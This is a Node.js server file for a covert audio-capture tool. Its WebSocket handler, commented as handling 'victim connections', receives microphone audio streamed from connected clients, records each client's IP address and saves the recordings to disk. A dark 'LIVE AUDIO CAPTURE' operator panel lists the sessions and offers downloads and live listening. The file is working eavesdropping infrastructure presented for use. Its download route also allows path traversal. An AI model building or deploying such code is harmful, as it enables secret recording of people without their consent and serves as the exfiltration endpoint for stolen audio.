const express = require("express");
const http = require("http");
const WebSocket = require("ws");
const fs = require("fs");
const path = require("path");

const app = express();
const server = http.createServer(app);
const wss = new WebSocket.Server({ server });

// CORS
app.use((req, res, next) => {
  res.setHeader("Access-Control-Allow-Origin", "*");
  res.setHeader("Access-Control-Allow-Headers", "Content-Type");
  res.setHeader("Access-Control-Allow-Methods", "GET, POST, OPTIONS");
  if (req.method === "OPTIONS") return res.sendStatus(204);
  next();
});

// ── Audio sessions store ──────────────────────────────────────
const sessions = [];
let sessionCount = 0;

// ── WebSocket — handle victim connections ─────────────────────
wss.on("connection", (ws, req) => {
  sessionCount++;
  const id = sessionCount;
  const time = new Date().toLocaleString("en-GB");
  const ip = req.socket.remoteAddress;

  // create save file
  const dir = path.join(__dirname, "audio_saves");
  if (!fs.existsSync(dir)) fs.mkdirSync(dir);
  const fname = path.join(dir, `session_${id}_${Date.now()}.webm`);
  const file = fs.createWriteStream(fname);

  const session = { id, time, ip, file: fname, chunks: 0 };
  sessions.push(session);

  console.log(`\n[+] Session #${id} connected — ${ip}`);
  console.log(`    Saving to: ${fname}`);

  ws.on("message", (chunk) => {
    session.chunks++;
    // write chunk to file
    file.write(chunk);
    process.stdout.write(`\r    [Session #${id}] chunks: ${session.chunks}`);
  });

  ws.on("close", () => {
    file.end();
    console.log(
      `\n[-] Session #${id} disconnected — ${session.chunks} chunks saved`,
    );
  });

  ws.on("error", () => {
    file.end();
  });
});

// ── Sessions API for panel ────────────────────────────────────
app.get("/api/sessions", (req, res) => {
  res.json({
    count: sessions.length,
    sessions: sessions.map((s) => ({
      id: s.id,
      time: s.time,
      ip: s.ip,
      chunks: s.chunks,
      file: path.basename(s.file),
    })),
  });
});

// download saved audio file
app.get("/api/download/:filename", (req, res) => {
  const fpath = path.join(__dirname, "audio_saves", req.params.filename);
  if (!fs.existsSync(fpath)) return res.status(404).send("not found");
  res.download(fpath);
});

// ── Panel ─────────────────────────────────────────────────────
app.get("/", (req, res) => {
  res.setHeader("Content-Type", "text/html");
  res.send(`<!DOCTYPE html>
<html>
<head>
<meta charset="UTF-8">
<title>Live Audio</title>
<style>
  * { box-sizing:border-box; margin:0; padding:0; }
  body { background:#0d0d0d; color:#ccc; font-family:monospace; display:flex; flex-direction:column; align-items:center; padding:40px; gap:16px; min-height:100vh; }
  h1 { font-size:14px; color:#e8e8e8; letter-spacing:.1em; }
  #status { font-size:12px; color:#555; }
  #status.live { color:#f87171; }
  .dot { display:inline-block; width:7px; height:7px; border-radius:50%; background:#f87171; margin-right:6px; animation:pulse 1s infinite; }
  @keyframes pulse { 0%,100%{opacity:1} 50%{opacity:.2} }
  .sessions { width:640px; max-width:95vw; display:flex; flex-direction:column; gap:10px; }
  .session { background:#141414; border:1px solid #222; border-radius:6px; overflow:hidden; }
  .session-head { padding:8px 14px; border-bottom:1px solid #222; display:flex; align-items:center; gap:10px; font-size:11px; }
  .s-id   { color:#fbbf24; }
  .s-time { color:#555; }
  .s-ip   { color:#60a5fa; }
  .s-live { color:#f87171; margin-left:auto; }
  .session-body { padding:12px 14px; display:flex; align-items:center; gap:12px; }
  .chunks { font-size:11px; color:#555; flex:1; }
  .dl-btn { background:none; border:1px solid #333; color:#555; padding:5px 12px; border-radius:4px; cursor:pointer; font-family:monospace; font-size:11px; text-decoration:none; }
  .dl-btn:hover { border-color:#4ade80; color:#4ade80; }
  .listen-btn { background:none; border:1px solid #333; color:#555; padding:5px 12px; border-radius:4px; cursor:pointer; font-family:monospace; font-size:11px; }
  .listen-btn:hover { border-color:#60a5fa; color:#60a5fa; }
  .listen-btn.active { border-color:#f87171; color:#f87171; }
  .empty { text-align:center; color:#333; padding:60px 0; font-size:12px; }
  #total { font-size:11px; color:#555; }
</style>
</head>
<body>
  <h1>🎤 LIVE AUDIO CAPTURE</h1>
  <div id="status">waiting for connections...</div>
  <div id="total">sessions: 0</div>
  <div class="sessions" id="sessions"><div class="empty">no sessions yet</div></div>

<script>
  var mediaSource   = null;
  var sourceBuffer  = null;
  var listenWs      = null;
  var activeSession = null;
  var queue         = [];

  // live listen via WebSocket relay
  function startListen(sessionId, btn) {
    if (listenWs) {
      listenWs.close();
      listenWs = null;
      if (activeSession === sessionId) {
        btn.textContent = 'Listen Live';
        btn.classList.remove('active');
        activeSession = null;
        return;
      }
    }

    activeSession = sessionId;
    btn.textContent = '⏹ Stop';
    btn.classList.add('active');

    // MediaSource for live playback
    var audio = document.createElement('audio');
    audio.controls = true;
    audio.style.cssText = 'width:100%;margin-top:10px;filter:invert(1) hue-rotate(180deg)';
    btn.parentNode.appendChild(audio);

    mediaSource = new MediaSource();
    audio.src   = URL.createObjectURL(mediaSource);

    mediaSource.onsourceopen = function() {
      sourceBuffer = mediaSource.addSourceBuffer('audio/webm;codecs=opus');
      sourceBuffer.onupdateend = function() {
        if (queue.length > 0 && !sourceBuffer.updating) {
          sourceBuffer.appendBuffer(queue.shift());
        }
      };

      // connect to relay WebSocket
      listenWs = new WebSocket('ws://' + location.host + '/listen/' + sessionId);
      listenWs.binaryType = 'arraybuffer';
      listenWs.onmessage = function(e) {
        if (sourceBuffer.updating || queue.length > 0) {
          queue.push(e.data);
        } else {
          sourceBuffer.appendBuffer(e.data);
        }
      };
      audio.play().catch(function(){});
    };
  }

  function poll() {
    fetch('/api/sessions')
      .then(function(r){ return r.json(); })
      .then(function(data) {
        document.getElementById('total').textContent = 'sessions: ' + data.count;
        if (!data.sessions.length) return;

        document.getElementById('status').innerHTML = '<span class="dot"></span>LIVE — ' + data.count + ' session(s) active';
        document.getElementById('status').className = 'live';

        document.getElementById('sessions').innerHTML = [...data.sessions].reverse().map(function(s) {
          return '<div class="session">'
            + '<div class="session-head">'
            + '<span class="s-id">#' + s.id + '</span>'
            + '<span class="s-time">' + s.time + '</span>'
            + '<span class="s-ip">' + s.ip + '</span>'
            + '<span class="s-live">' + s.chunks + ' chunks</span>'
            + '</div>'
            + '<div class="session-body">'
            + '<span class="chunks">File: ' + s.file + '</span>'
            + '<button class="listen-btn" onclick="startListen(' + s.id + ', this)">Listen Live</button>'
            + '<a class="dl-btn" href="/api/download/' + s.file + '" download>Download</a>'
            + '</div>'
            + '</div>';
        }).join('');
      }).catch(function(){});
  }

  poll();
  setInterval(poll, 2000);
</script>
</body>
</html>`);
});

// ── Start ─────────────────────────────────────────────────────
server.listen(3000, "0.0.0.0", () => {
  console.log(`
  server is running on http://localhost:3000
  `);
});
